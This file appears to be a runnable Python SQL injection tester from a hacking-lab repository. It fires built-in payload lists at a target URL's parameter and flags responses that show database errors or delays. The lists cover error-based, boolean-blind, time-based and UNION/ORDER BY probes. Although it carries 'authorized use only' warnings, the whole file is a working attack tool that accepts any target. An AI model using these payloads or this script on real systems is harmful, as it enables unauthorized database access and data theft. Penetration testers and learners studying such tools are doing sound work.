#!/usr/bin/env python3
"""
dockerariy-haxlab | web-attacks/sqli_tester.py
Manual SQLi payload tester — for authorized testing only
Usage: python3 sqli_tester.py -u "http://localhost:8080/vuln?id=1" -p id
"""

import argparse
import time
import urllib.parse
import urllib.request
import urllib.error


C = {
    "r": "\033[91m", "g": "\033[92m", "y": "\033[93m",
    "c": "\033[96m", "b": "\033[1m",  "d": "\033[2m", "x": "\033[0m"
}

PAYLOADS = {
    "Error-Based": [
        "' ",
        "'' ",
        "' OR '1'='1",
        "' OR 1=1--",
        "' OR 1=1#",
        "admin'--",
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
    ],
    "Boolean-Based Blind": [
        "' AND 1=1--",
        "' AND 1=2--",
        "' AND 'a'='a",
        "' AND 'a'='b",
    ],
    "Time-Based Blind": [
        "'; SELECT SLEEP(3)--",
        "' OR SLEEP(3)--",
        "'; WAITFOR DELAY '0:0:3'--",
    ],
    "UNION Detection": [
        "' ORDER BY 1--",
        "' ORDER BY 2--",
        "' ORDER BY 3--",
        "' ORDER BY 4--",
        "' ORDER BY 5--",
    ],
}

BANNER = f"""
{C['g']}{C['b']}[ dockerariy-haxlab | SQLi Tester ]{C['x']}
{C['d']}manual payload tester — authorized use only{C['x']}
"""


def test_payload(base_url: str, param: str, payload: str, method: str, timeout: int) -> dict:
    encoded = urllib.parse.quote(payload, safe="")
    start = time.time()
    status = None
    length = 0
    error_keywords = ["error", "syntax", "mysql", "sqlite", "postgresql", "ORA-", "Warning"]

    try:
        if method.upper() == "GET":
            # inject into query param
            if "?" in base_url:
                url = base_url + urllib.parse.quote(payload)
            else:
                url = f"{base_url}?{param}={encoded}"
            req = urllib.request.Request(url, headers={"User-Agent": "haxlab-sqli-tester/1.0"})
            with urllib.request.urlopen(req, timeout=timeout) as r:
                body = r.read().decode(errors='replace')
                status = r.status
                length = len(body)
                has_error = any(k.lower() in body.lower() for k in error_keywords)
        else:
            data = urllib.parse.urlencode({param: payload}).encode()
            req = urllib.request.Request(base_url, data=data,
                                          headers={"User-Agent": "haxlab-sqli-tester/1.0",
                                                   "Content-Type": "application/x-www-form-urlencoded"})
            with urllib.request.urlopen(req, timeout=timeout) as r:
                body = r.read().decode(errors='replace')
                status = r.status
                length = len(body)
                has_error = any(k.lower() in body.lower() for k in error_keywords)

    except urllib.error.HTTPError as e:
        status = e.code
        has_error = True
        body = ""
        length = 0
    except Exception as e:
        return {"payload": payload, "status": "ERR", "time": 0, "length": 0, "interesting": False, "err": str(e)}

    elapsed = round(time.time() - start, 2)
    interesting = has_error or (method == "GET" and elapsed >= 2.5)

    return {
        "payload": payload,
        "status": status,
        "time": elapsed,
        "length": length,
        "interesting": interesting,
    }


def run(url: str, param: str, method: str, timeout: int, category: str | None):
    print(BANNER)
    print(f"  {C['c']}URL    :{C['x']} {url}")
    print(f"  {C['c']}Param  :{C['x']} {param}")
    print(f"  {C['c']}Method :{C['x']} {method.upper()}")
    print(f"  {C['y']}⚠ Only use on systems you own or have permission to test{C['x']}\n")

    cats = {category: PAYLOADS[category]} if category and category in PAYLOADS else PAYLOADS

    for cat_name, payloads in cats.items():
        print(f"\n{C['b']}── {cat_name} {'─'*(50-len(cat_name))}{C['x']}")
        print(f"  {'STATUS':<8} {'TIME':>6}  {'LEN':>7}  PAYLOAD")
        print(f"  {'─'*6}  {'─'*6}  {'─'*7}  {'─'*30}")

        for payload in payloads:
            result = test_payload(url, param, payload, method, timeout)
            flag = f"  {C['r']}{C['b']}◄ INTERESTING{C['x']}" if result["interesting"] else ""
            status_c = C['g'] if str(result['status']).startswith('2') else C['y']
            time_c   = C['r'] if result['time'] >= 2.5 else C['x']
            print(f"  {status_c}{result['status']:<6}{C['x']}  {time_c}{result['time']:>5}s{C['x']}  "
                  f"{result['length']:>7}  {C['d']}{repr(payload)[:45]}{C['x']}{flag}")

    print(f"\n{C['g']}[✓] Done. Review INTERESTING results manually.{C['x']}\n")


def main():
    p = argparse.ArgumentParser(description="SQLi payload tester")
    p.add_argument("-u", "--url",      required=True, help="Target URL")
    p.add_argument("-p", "--param",    default="id",  help="Parameter to inject")
    p.add_argument("-m", "--method",   default="GET", help="HTTP method (GET/POST)")
    p.add_argument("-t", "--timeout",  type=int, default=5, help="Request timeout")
    p.add_argument("-c", "--category", help="Only run one category")
    args = p.parse_args()
    run(args.url, args.param, args.method, args.timeout, args.category)


if __name__ == "__main__":
    main()
